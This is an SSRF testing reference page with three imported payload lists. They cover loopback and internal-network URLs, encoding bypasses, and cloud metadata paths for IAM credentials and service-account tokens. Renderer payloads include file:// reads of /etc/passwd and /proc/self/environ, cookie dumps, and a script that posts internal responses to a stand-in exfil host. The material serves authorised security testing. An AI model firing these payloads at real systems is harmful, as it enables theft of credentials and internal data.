<!-- status: done -->
## WEB-HUNT-32 · Server-Side Request Forgery (SSRF) {#web-hunt-32}

> **Source — OWASP-Hunting v1.0.2** · repo category `SSRF` · group *Server-side*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-SRV-02 · SSRF](#web-srv-02)

> ⚠ **Lab / authorised use only — payloads here can modify data, execute code, or disrupt service.** Use non-destructive proofs; never run in production.

### In plain English [SRB]
You make the server fetch a URL you choose, reaching internal services and cloud metadata (169.254.169.254) the attacker can't hit directly.

### Description
Server-Side Request Forgery (SSRF) is a web security vulnerability that allows an attacker to induce the server-side application to make HTTP requests to an arbitrary domain of the attacker's choosing. This can lead to unauthorized access to internal systems, cloud metadata endpoints, or other sensitive resources.

### Common Attack Vectors
- URL parameters
- File upload (via URL)
- Webhook endpoints
- PDF generators
- Image processing services
- API integrations

### Testing Approach
Submit URLs pointing to internal resources, cloud metadata endpoints, or localhost to test if the application makes requests to those resources.

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>advanced-ssrf-payloads.txt</code> — 52 lines [OWASP-Hunting]</summary>

~~~~text
# SSRF Parser, Redirect and Cloud Context Payloads

# Controlled callback paths: a server-side marker callback proves a request, not internal data exposure
https://collector.example.test/ssrf/direct-marker
https://collector.example.test/ssrf/pdf-marker
https://collector.example.test/ssrf/image-marker
{"url":"https://collector.example.test/ssrf/webhook-marker","event":"ssrf-lab-control"}

# Redirect chain: configure each location on the controlled redirect server, then observe each hop
https://redirect.example.test/ssrf/one-hop-to-loopback
https://redirect.example.test/ssrf/two-hops-to-loopback
https://redirect.example.test/ssrf/redirect-to-ipv6
https://redirect.example.test/ssrf/scheme-change

# URL parser / normalization controls; library acceptance varies, so record parsed host and connected peer
http://127.1:8080/ssrf-lab/identity
http://0177.0.0.1:8080/ssrf-lab/identity
http://2130706433:8080/ssrf-lab/identity
http://[::ffff:7f00:1]:8080/ssrf-lab/identity
http://[0:0:0:0:0:ffff:7f00:1]:8080/ssrf-lab/identity
http://localhost.:8080/ssrf-lab/identity
http://allowed.example.test@127.0.0.1:8080/ssrf-lab/identity
http://127.0.0.1:8080/ssrf-lab/identity#allowed.example.test
http://allowed.example.test\@127.0.0.1:8080/ssrf-lab/identity

# DNS rebinding sequence: controlled DNS zone and private mock server only
http://rebind.example.test:8080/ssrf-lab/dns-marker

# In a mock metadata service, send GET /computeMetadata/v1/instance/id with the header below.
Metadata-Flavor: Google
http://metadata.google.internal/computeMetadata/v1/instance/id

# Azure metadata context: harmless instance metadata, mock service first
Metadata: true
http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01&format=json

# AWS IMDSv2 sequence: mock PUT issues a synthetic token; GET requires that token
X-aws-ec2-metadata-token-ttl-seconds: 60
# Request 2: GET /latest/meta-data/instance-id using the mock token header.
X-aws-ec2-metadata-token: LAB_IMDSV2_TOKEN
http://169.254.169.254/latest/meta-data/instance-id
http://[fd00:ec2::254]/latest/meta-data/instance-id

# Lab fetcher JSON: only relevant when the application actually exposes method/header configuration
{"url":"http://metadata-mock.example.test/computeMetadata/v1/instance/id","method":"GET","headers":{"Metadata-Flavor":"Google"}}
{"url":"http://metadata-mock.example.test/metadata/instance/compute?api-version=2021-02-01&format=json","method":"GET","headers":{"Metadata":"true"}}
{"url":"http://metadata-mock.example.test/latest/api/token","method":"PUT","headers":{"X-aws-ec2-metadata-token-ttl-seconds":"60"}}
{"url":"http://metadata-mock.example.test/latest/meta-data/instance-id","method":"GET","headers":{"X-aws-ec2-metadata-token":"LAB_IMDSV2_TOKEN"}}

# Processing entry points: independently verify which component made the request using fixture logs
<html><body><img src="https://collector.example.test/ssrf/pdf-image-control" alt="SSRF PDF fixture"></body></html>
<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"><image href="https://collector.example.test/ssrf/svg-image-control" width="16" height="16"/></svg>
~~~~

</details>

<details class="payloads"><summary><code>headless-renderer-payloads.txt</code> — 117 lines [OWASP-Hunting]</summary>

~~~~text
# SSRF via HTML/PDF Renderers, Headless Browsers and Document Converters
# Content processed server-side by a browser engine or converter. Place in a field that is rendered to PDF/image or fetched for a preview. Replace oast.example.test.

# Basic outbound-interaction probes (HTML content rendered server-side)
<img src="http://oast.example.test/render-img">
<link rel="stylesheet" href="http://oast.example.test/render.css">
<script src="http://oast.example.test/render.js"></script>
<iframe src="http://oast.example.test/render-frame"></iframe>
<object data="http://oast.example.test/render-object"></object>
<embed src="http://oast.example.test/render-embed">
<video src="http://oast.example.test/render-video"></video>
<audio src="http://oast.example.test/render-audio"></audio>
<img srcset="http://oast.example.test/render-srcset 1x">
<picture><source srcset="http://oast.example.test/render-picture"><img src=x></picture>
<body background="http://oast.example.test/render-bg">
<input type="image" src="http://oast.example.test/render-input">
<svg><image href="http://oast.example.test/render-svg"/></svg>
<style>@import url(http://oast.example.test/render-import.css);</style>
<div style="background:url(http://oast.example.test/render-css)">x</div>
<style>@font-face{font-family:x;src:url(http://oast.example.test/render-font)}body{font-family:x}</style>
<meta http-equiv="refresh" content="0;url=http://oast.example.test/render-refresh">
<base href="http://oast.example.test/">
<form action="http://oast.example.test/render-form" method="post"><input name="a" value="b"></form><script>document.forms[0].submit()</script>

# JavaScript in the renderer: read internal responses and send them out
<script>fetch('http://127.0.0.1/').then(r=>r.text()).then(t=>fetch('http://oast.example.test/exfil',{method:'POST',body:t}))</script>
<script>var x=new XMLHttpRequest();x.open('GET','http://127.0.0.1/',false);x.send();document.body.innerText=x.responseText</script>
<script>document.write('<iframe src="http://127.0.0.1/" width=800 height=600>')</script>
<script>document.write(location.href+' | '+document.domain)</script>
<script>document.write(navigator.userAgent)</script>
<script>document.write(document.cookie)</script>
<script>document.write(window.location.protocol+'//'+window.location.host)</script>
<script>document.write(typeof process!=='undefined'?'node':'browser')</script>
<script>new Image().src='http://oast.example.test/js?ua='+encodeURIComponent(navigator.userAgent)</script>

# Local file read through the renderer (file:// handling differs per tool)
<iframe src="file:///etc/hostname" width="800" height="200"></iframe>
<embed src="file:///etc/hostname" width="800" height="200">
<object data="file:///etc/hostname" width="800" height="200"></object>
<img src="file:///etc/hostname">
<link rel="attachment" href="file:///etc/hostname">
<annotation file="/etc/hostname" content="/etc/hostname" icon="Graph" title="Attached File: /etc/hostname" pos-x="195"/>
<script>x=new XMLHttpRequest;x.onload=function(){document.write(this.responseText)};x.open('GET','file:///etc/hostname');x.send()</script>
<script>document.write('<iframe src=file:///etc/hostname></iframe>')</script>
<iframe src="file:///C:/Windows/win.ini" width="800" height="200"></iframe>
<iframe src="file:///proc/self/environ" width="800" height="200"></iframe>

# Cloud metadata via the renderer
<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="400"></iframe>
<script>fetch('http://169.254.169.254/latest/meta-data/').then(r=>r.text()).then(t=>document.write(t))</script>
<iframe src="http://metadata.google.internal/computeMetadata/v1/?recursive=true" width="800" height="400"></iframe>
<iframe src="http://169.254.169.254/metadata/instance?api-version=2021-02-01" width="800" height="400"></iframe>

# DNS rebinding and redirect-based bypass of an allow-list that checks only the first URL
<iframe src="http://rebind.oast.example.test/"></iframe>
<iframe src="http://oast.example.test/redirect-to-internal"></iframe>
<img src="http://oast.example.test/redirect?to=http://127.0.0.1/">
# redirect fixture: respond 302 with Location: http://169.254.169.254/latest/meta-data/ (observe whether the renderer follows)

# wkhtmltopdf (legacy WebKit): local file inclusion via XHR and iframe (version-dependent behaviour)
<iframe src="file:///etc/hostname"></iframe>
--disable-local-file-access

# Headless Chrome / Puppeteer / Playwright: navigation and DevTools exposure
chrome://version
about:blank
view-source:http://127.0.0.1/
http://127.0.0.1:9222/json
http://127.0.0.1:9222/json/version
http://localhost:9222/json/list
ws://127.0.0.1:9222/devtools/browser/
http://127.0.0.1:9229/json
javascript:document.title='render-marker'
data:text/html,<script>document.title='render-marker'</script>
--remote-debugging-port=9222
--no-sandbox
--disable-web-security
--allow-file-access-from-files

# Link preview / unfurl / URL import fetchers (server fetches a URL and parses metadata)
http://oast.example.test/preview
http://oast.example.test/preview.html with <meta property="og:image" content="http://127.0.0.1/">
http://oast.example.test/preview.html with <link rel="icon" href="http://127.0.0.1/">
http://oast.example.test/oembed.json
http://oast.example.test/feed.xml
http://oast.example.test/sitemap.xml
http://oast.example.test/redirect-to-internal
http://oast.example.test/slow-response (hold the connection open to detect timeouts)
http://oast.example.test/large-response (large body to detect size limits)

# SVG, XML and document formats that trigger fetches
<svg xmlns="http://www.w3.org/2000/svg"><image href="http://oast.example.test/svg-image"/></svg>
<svg xmlns="http://www.w3.org/2000/svg"><use href="http://oast.example.test/ext.svg#a"/></svg>
<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="http://127.0.0.1/"/></foreignObject></svg>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://oast.example.test/doc-xxe">]><r>&x;</r>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>docx-marker</w:t></w:r></w:p></w:body></w:document>
{\rtf1{\field{\*\fldinst INCLUDEPICTURE "http://oast.example.test/rtf-marker"}}}

# Markdown and Office-to-PDF fixtures
![x](http://oast.example.test/md-image)
[x](http://oast.example.test/md-link)
<img src="http://oast.example.test/md-html">
=IMAGE("http://oast.example.test/sheet-image")
=HYPERLINK("http://oast.example.test/sheet-link","x")

# ImageMagick / Ghostscript / ffmpeg delegates reaching the network (see also Command-Injection/argument-injection-payloads.txt)
push graphic-context
viewbox 0 0 640 480
fill 'url(http://oast.example.test/magick-marker.jpg)'
pop graphic-context
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:1.0,
http://oast.example.test/ffmpeg-marker.ts
#EXT-X-ENDLIST
%!PS-Adobe-3.0 EPSF-3.0
%%BoundingBox: 0 0 100 100
~~~~

</details>

<details class="payloads"><summary><code>ssrf-payloads.txt</code> — 110 lines [OWASP-Hunting]</summary>

~~~~text
# SSRF (Server-Side Request Forgery) Payloads

# Basic SSRF
http://127.0.0.1
http://localhost
http://0.0.0.0
http://[::1]
http://[::]

# Port scanning
http://127.0.0.1:22
http://127.0.0.1:80
http://127.0.0.1:443
http://127.0.0.1:3306
http://127.0.0.1:5432
http://127.0.0.1:6379
http://127.0.0.1:8080
http://127.0.0.1:27017

# Cloud metadata endpoints
# AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data/

# Google Cloud
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/

# Digital Ocean
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/id

# Internal network scanning
http://192.168.0.1
http://192.168.1.1
http://10.0.0.1
http://172.16.0.1

# Protocol handlers
file:///etc/passwd
file:///c:/windows/win.ini
dict://127.0.0.1:11211/
gopher://127.0.0.1:6379/_INFO
ldap://127.0.0.1:389
tftp://127.0.0.1:69

# Bypassing filters
# Using decimal IP (127.0.0.1 in decimal)
http://2130706433
# Using decimal IP (192.168.0.1 in decimal)
http://3232235521

# Using octal IP
http://0177.0.0.1
http://0x7f.0x0.0x0.0x1

# Using hex IP
http://0x7f000001
http://0x7f.0x0.0x0.0x1

# DNS rebinding
http://spoofed.burpcollaborator.net

# URL encoding
http://127.0.0.1%23@example.com
http://example.com@127.0.0.1
http://127.0.0.1%00.example.com
http://127.0.0.1%2f%2f@example.com

# IPv6 localhost
http://[::1]
http://[0:0:0:0:0:0:0:1]
http://[0000:0000:0000:0000:0000:0000:0000:0001]

# Redirect-based SSRF
http://redirect.example.com?url=http://127.0.0.1

# AWS IMDSv2 (requires token)
TOKEN=`curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"`
curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/

# Advanced cloud metadata & instance identity
http://169.254.169.254/latest/dynamic/instance-identity/signature
http://metadata.google.internal/computeMetadata/v1/oslogin/
http://[fd00:ec2::254]/latest/dynamic/instance-identity/document
http://169.254.169.254/latest/meta-data/iam/security-credentials/attacker-role

# Numeric / encoded host bypasses (additional forms)
http://2130706433:80
http://017700000001
https://0x7f000001
http://[::ffff:127.0.0.1]:8080

# Additional protocol handlers
ftp://127.0.0.1
tftp://[::1]:69
gopher://localhost:11211/_stats%0d%0a
http://%2f%2fvar%2frun%2fdocker.sock/containers/json

# Expanded internal network ranges
http://10.0.0.0
http://172.16.0.0
http://192.168.0.0
http://169.254.0.0
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `SSRF` (README + advanced-ssrf-payloads.txt, headless-renderer-payloads.txt, ssrf-payloads.txt), MIT-licensed. Cross-ref: WEB-SRV-02 · SSRF.
